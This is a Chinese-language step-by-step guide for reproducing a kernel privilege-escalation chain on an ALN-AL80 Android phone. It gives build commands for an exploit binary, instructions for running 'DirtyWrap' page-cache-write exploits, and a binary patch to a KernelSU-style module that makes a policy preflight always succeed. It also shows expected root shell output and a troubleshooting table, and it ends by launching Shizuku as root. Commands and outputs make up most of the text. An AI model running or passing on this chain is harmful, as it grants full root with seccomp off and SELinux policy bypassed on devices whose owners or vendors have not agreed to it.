# 06 · 从头复现

一切都在**自己拥有的** ALN-AL80 测试机上操作。每次完整流程前先 `adb reboot`。
所有修改仅在内存里，panic 重启是正常现象。

## 0. 主机侧准备

- `adb`（连接设备）；
- `aarch64-linux-gnu-gcc`（编译 timer_dev / gr2）；
- `python3`（打 ko 补丁）。

## 1. 编译 `timer_dev`

`src/` 里是完整源码，直接编：

```sh
cd src
aarch64-linux-gnu-gcc -O2 -static -pthread -o ../timer_dev timer.c
```

需要同目录有 `kbuilds.h`、`kbuilds/5.10.43-aln.h`、`ko_syms.inc`（都在本仓库 `src/`）。

## 2. 准备第三方文件（不随仓库分发）

| 文件 | 来源 |
|---|---|
| `bakasu-custom.ko` | `cve43499-aln` 的 `artifacts/`（420240 B，md5 `d8363ebab9c79b4744fab4317dccd252`） |
| `ksud_bakasu`（= `libksud.so`） | 同上（5973320 B，md5 `1698ba33d1ed371f477d79fc64be9530`） |
| BakaSU Manager APK | 同上（`BakaSU.apk`，md5 `403b7809bf1e739180e1ff13998b2ce3`） |
| `libshizuku.so` | 设备上 Shizuku APK 内 `lib/arm64/libshizuku.so`（16680 B，md5 `24cfabcfe55e665fecae845bccde7111`） |
| `dwpo_exp` `dwtrace_exp` `dwbridge_exp` `reon` | 设备 `/data/local/tmp/` 已有（DirtyWrap 工具集） |

## 3. 给 ko 打补丁（得到 `bakasu_aln_mgr.ko`）

```sh
python3 tools/patch_bakasu_ko.py bakasu-custom.ko bakasu_aln_mgr.ko \
        --preflight --manager-stub
# 期望 md5 d3211685744dcbc37ae3ec87093e968a
```

补丁内容（详见 `docs/04-manager-ui.md`、`docs/03-bakasu-load.md`）：
- `ksu_borrowed_policy_preflight` → `mov w0,#0; ret`；
- `do_track_throne` → `ksu_unregister_all_manager(); ksu_register_manager(10212, 0); ret`。

## 4. 把文件推到设备

```sh
S=2MM0…1448            # 你的设备序列号
adb push timer_dev                  /data/local/tmp/timer_dev
adb push bakasu_aln_mgr.ko          /data/local/tmp/kernelsu_modtest.ko
adb push ksud_bakasu                /data/local/tmp/ksud_bakasu
adb push tools/start_shizuku.sh     /data/local/tmp/start_shizuku.sh
adb shell 'chmod 755 /data/local/tmp/timer_dev /data/local/tmp/ksud_bakasu /data/local/tmp/start_shizuku.sh'
# libshizuku.so（从 Shizuku APK 里拷）
adb shell 'cp "$(pm path moe.shizuku.privileged.api | head -1 | sed s/^package:// | xargs dirname)/lib/arm64/libshizuku.so" /data/local/tmp/libshizuku.so'
adb shell 'chmod 755 /data/local/tmp/libshizuku.so; md5sum /data/local/tmp/libshizuku.so'
# 日志文件要先由 adb shell 建好并 chmod 666（root shell 无 dac_override，建不了）
adb shell 'touch /data/local/tmp/shizuku.log; chmod 666 /data/local/tmp/shizuku.log'
```

（可选）编两个探针：

```sh
aarch64-linux-gnu-gcc -static -O2 -o ksuprobe src/ksuprobe.c
aarch64-linux-gnu-gcc -static -O2 -o ksumgr   src/ksumgr.c
adb push ksuprobe ksumgr /data/local/tmp/
```

## 5. 重启 + 开 trace + DirtyWrap 三件套

```sh
adb reboot
# 等开机完成：adb shell getprop sys.boot_completed == 1
adb shell 'echo 65536 > /sys/kernel/tracing/buffer_size_kb; echo 1 > /sys/kernel/tracing/tracing_on; echo > /sys/kernel/tracing/trace'
adb shell 'cd /data/local/tmp && ./dwpo_exp; ./dwtrace_exp; ./dwbridge_exp'
```

`dwpo_exp` / `dwtrace_exp` / `dwbridge_exp` 各自会打印 `=== verify ===` 等输出；
三个都是 init 域页缓存写工具，退出后即生效（`dwbridge_exp` 的桥要保持后台就由后续流程带着）。

## 6. 跑 TimerRoot + 加载 BakaSU ko

```sh
adb shell 'cd /data/local/tmp; (setsid ./reon 1500 >/dev/null 2>&1 &); sleep 1; (setsid ./timer_dev modtest > timer_bk18.log 2>&1 &)'
# 轮询（约 60~120 秒）：
adb shell 'grep -E "MODULE LOADED|ksu test|orchestrate done|abort this boot" /data/local/tmp/timer_bk18.log | tail'
```

看到 `[+] MODULE LOADED (rc=0)` 即成功，接着会有：

```
[mod] ksu get_info ret=0 ver=35261 flags=0x5 features=0x7 uapi=6
[+] modtest orchestrate done
```

如果日志出现 `modtest: capability avc node cached already; abort this boot`：
**直接 `adb reboot` 再跑一遍**。

## 7. 验证 BakaSU su

```sh
adb shell 'printf "id; cat /proc/self/attr/current\nexit\n" | /data/local/tmp/ksud_bakasu debug su'
```

期望：

```
uid=0(root) gid=0(root) groups=0(root) context=u:r:shell:s0
u:r:shell:s0
```

（可选）验证 manager 链表：

```sh
adb shell 'printf "cd /data/local/tmp; ./ksumgr\nexit\n" | /data/local/tmp/ksud_bakasu debug su'
# 期望 GET_MANAGERS total=1  mgr[0] uid=10212 sig_idx=0
```

## 8. 以 root 启动 Shizuku

```sh
adb shell 'printf "sh /data/local/tmp/start_shizuku.sh\nexit\n" | /data/local/tmp/ksud_bakasu debug su 2>&1 | tail -20'
```

期望（`logs/shizuku_starter.log` 的样子）：

```
info: switching mount namespace to init...
info: starter begin
info: killing old process...
info: starting server...
info: shizuku_server pid is <pid>
info: shizuku_starter exit with 0
```

验证：

```sh
adb shell 'p=$(pidof shizuku_server); echo pid=$p; grep -E "^Uid|^Gid|^Seccomp|^CapEff" /proc/$p/status; cat /proc/$p/attr/current'
```

期望：`Uid: 0 0 0 0`、`CapEff: 000001ffffffffff`、`Seccomp: 0`、域 `u:r:shell:s0`；
logcat 里可以看到 `ShizukuManagerProvider` 由 shizuku_server 的 pid 拉起。

## 9. 一条龙脚本

```sh
KO=./bakasu_aln_mgr.ko bash tools/run_flow.sh
```

`tools/run_flow.sh` 做了第 5~8 步（重启 → 准备 trace → 跑 `timer_dev modtest` →
验证 su → 启动 Shizuku → 验证并拉日志）。需要先完成第 4 步的文件推送。

## 10. 常见问题

| 现象 | 处理 |
|---|---|
| `abort this boot`（avc node cached） | 重启后再跑 |
| 设备中途重启/失联 | 多为内核 panic，等上线后从第 5 步重来 |
| `init_module#0 rc=-1 errno=13` 后没有 `init_module#1` | 看 `post-init avc nodes n=`；n=0 说明没抓到 system 节点，重启重试 |
| `su` 报 EPERM | 检查 `MODTEST_UARGS` 是否含 `allow_shell=1`，ko 是否打了补丁 |
| `start_shizuku.sh` 说日志不可写 | 先用 adb shell `touch` + `chmod 666`（root shell 无 dac_override） |
| Shizuku 没起来 | `cat /data/local/tmp/shizuku.log` 看 starter 输出；确认 `libshizuku.so` md5 |
